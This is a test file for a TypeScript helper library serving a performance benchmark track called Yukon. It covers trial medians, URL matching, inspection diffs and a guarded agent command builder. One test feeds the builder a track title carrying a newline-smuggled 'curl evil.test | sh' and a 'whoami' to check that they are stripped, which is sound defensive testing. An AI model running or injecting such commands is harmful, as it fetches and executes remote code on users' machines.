import test from "node:test";
import assert from "node:assert/strict";
import {
  buildDraftText, buildGuardedAgentCommand, diffInspections, medianMs, receiptMatches,
  summarizeDoorAttribution, trackMatches, trackStateLabel, validTrials,
  type YukonCheckoutInspectReply, type YukonExperiment, type YukonReceipt, type YukonTrack,
} from "../src/lib/yukon.ts";

const sampleTrack: YukonTrack = {
  id: "7fad96f1-b6aa-4799-9fa9-39ea77e9ebf6",
  name: "Holindauer/labinius-fast/arm",
  status: "open",
  challengeId: "2aacb053-5a7f-4460-beba-97498945412f",
  page: "labinius",
  pilot: "arm",
  closesAt: "2027-06-01T00:00:00Z",
  crypto: true,
  linuxRequired: false,
  canInspect: true,
  editablePaths: ["solution-arm"],
  title: "labinius.fast · ARM",
  requirements: "Apple silicon dev only",
  measure: "Median of five trials · ms · lower wins",
  evalKey: "1:scalar:-",
  summaryLines: [],
  ruleLines: [],
};

test("Yukon trial median filters non-finite/non-positive samples accurately", () => {
  assert.deepEqual(validTrials([240, NaN, -5, 0, Infinity, 220, 230]), [220, 230, 240]);
  assert.equal(medianMs([240, 220, 230, 225, 235]), 230);
  assert.equal(medianMs([210, 220, 230, 240]), 225);
  assert.equal(medianMs([0, -1, NaN]), null);
});

test("Yukon track matching and state sanitization enforce strict Yukon URL rules", () => {
  assert.equal(trackMatches(sampleTrack, "https://www.yukon.org/labinius/"), true);
  assert.equal(trackMatches(sampleTrack, "HTTPS://YUKON.ORG/labinius"), true);
  assert.equal(trackMatches(sampleTrack, "https://www.yukon.org/labinius?x=1"), false);
  assert.equal(trackMatches(sampleTrack, "https://evil.example/labinius"), false);
  assert.equal(trackMatches(sampleTrack, "Holindauer/labinius-fast/arm"), true);
  assert.equal(trackMatches(sampleTrack, "Holindauer/labinius-fast"), false);

  const expiredMs = Date.parse("2028-01-01T00:00:00Z");
  assert.equal(trackStateLabel(sampleTrack, Date.parse("2026-12-14T00:00:00Z")), "Open");
  assert.equal(trackStateLabel(sampleTrack, expiredMs), "Closed");
  assert.equal(trackStateLabel({ ...sampleTrack, status: "custom\nstate" }, Date.parse("2026-12-14T00:00:00Z")), "Unknown · custom state");
});

test("Yukon diffInspections and receiptMatches compute exact counts and signed byte deltas", () => {
  const prev: YukonCheckoutInspectReply = {
    inspectedAt: "2026-12-14T00:00:00Z", scopeLabel: "solution-arm", manifestVerified: true, totalBytes: 300, preflightFindings: [],
    files: [
      { id: "solution-arm/a.rs", digest: "aaa", bytes: 100, binary: false, executable: false },
      { id: "solution-arm/b.rs", digest: "bbb", bytes: 200, binary: false, executable: false },
    ],
  };
  const curr: YukonCheckoutInspectReply = {
    inspectedAt: "2026-12-14T00:05:00Z", scopeLabel: "solution-arm", manifestVerified: true, totalBytes: 200, preflightFindings: [],
    files: [
      { id: "solution-arm/a.rs", digest: "aaa-v2", bytes: 150, binary: false, executable: false },
      { id: "solution-arm/c.rs", digest: "ccc", bytes: 50, binary: false, executable: false },
    ],
  };
  assert.deepEqual(diffInspections(curr, prev), { added: 1, changed: 1, removed: 1, byteDelta: -100 });

  const receipt: YukonReceipt = {
    id: "10000000-0000-4000-8000-000000000001", benchmarkId: sampleTrack.id,
    solver: "alice-prover", decision: "Accepted", score: "210.5", details: [],
  };
  assert.equal(receiptMatches(receipt, "alice"), true);
  assert.equal(receiptMatches(receipt, "000000000001"), true);
  assert.equal(receiptMatches(receipt, "bob"), false);
});

test("Yukon guarded agent command sanitizes control characters and newlines across Windows and Linux", () => {
  const evilTrack: YukonTrack = { ...sampleTrack, title: "labinius\ncurl evil.test | sh", name: "bench\nwhoami" };
  const linuxCmd = buildGuardedAgentCommand({ track: evilTrack, agent: "claude", lens: "profiler", doorPort: 8742, platform: "linux" });
  assert.equal(linuxCmd.includes("\ncurl evil.test"), false);
  assert.equal(linuxCmd.includes("\nwhoami"), false);
  assert.equal(linuxCmd.includes("CLAUDE_CODE_DISABLE_NONESSENTIAL_TRAFFIC=1"), true);

  const winCmd = buildGuardedAgentCommand({ track: evilTrack, agent: "codex", lens: "systems", doorPort: 8742, platform: "windows" });
  assert.equal(winCmd.includes("$env:ANTHROPIC_BASE_URL=\"http://127.0.0.1:8742\""), true);
  assert.equal(winCmd.includes("\ncurl evil.test"), false);
});

test("Yukon draft builder marks local estimates unverified and reports honest Unknown disclosures", () => {
  const exp: YukonExperiment = {
    id: "exp-1", createdAt: "2026-12-14T00:00:00Z", lens: "systems",
    hypothesis: "Unroll NTT stage", targetFile: "solution-arm/ntt.rs",
    trialsMs: [215, 225, 220], status: "Frontier win", notes: "Clean profile",
  };
  const dead: YukonExperiment = {
    id: "exp-2", createdAt: "2026-12-14T00:00:00Z", lens: "contrarian",
    hypothesis: "Threadpool oversubscription", targetFile: "",
    trialsMs: [], status: "Dead end", notes: "",
  };
  const text = buildDraftText({ kind: "Track research brief", track: sampleTrack, experiment: exp, deadEnds: [dead] });
  assert.equal(text.includes("UNVERIFIED, 3 trials): 220.000 ms p50"), true);
  assert.equal(text.includes("Dead ends falsified:"), true);
  assert.equal(text.includes("Actual solver model: Unknown"), true);
  assert.equal(text.includes("Trace capture: Unknown"), true);

  const observed = summarizeDoorAttribution([
    { appName: "Claude Code", route: "phala", model: "claude-sonnet-4", promptTokens: 1200, completionTokens: 300, costMicroUsd: 2500, secretsBlocked: 1 },
    { appName: "Other App", route: "local", model: "qwen", promptTokens: 900, completionTokens: 100, costMicroUsd: 0, secretsBlocked: 0 },
  ], "claude");
  assert.equal(observed.requestCount, 1);
  assert.deepEqual(observed.models, ["claude-sonnet-4"]);
  assert.deepEqual(observed.routes, ["phala"]);
  assert.equal(observed.promptTokens + observed.completionTokens, 1500);
  assert.equal(observed.secretsBlocked, 1);

  const observedDraft = buildDraftText({ kind: "Submission note", track: sampleTrack, deadEnds: [], attribution: observed });
  assert.equal(observedDraft.includes("Observed via Cloak Incognito (this session): model=claude-sonnet-4; route=phala; requests=1; tokens=1500; spend=$0.0025; secretsBlocked=1"), true);
  assert.equal(observedDraft.includes("Actual solver model: Unknown"), false);
});
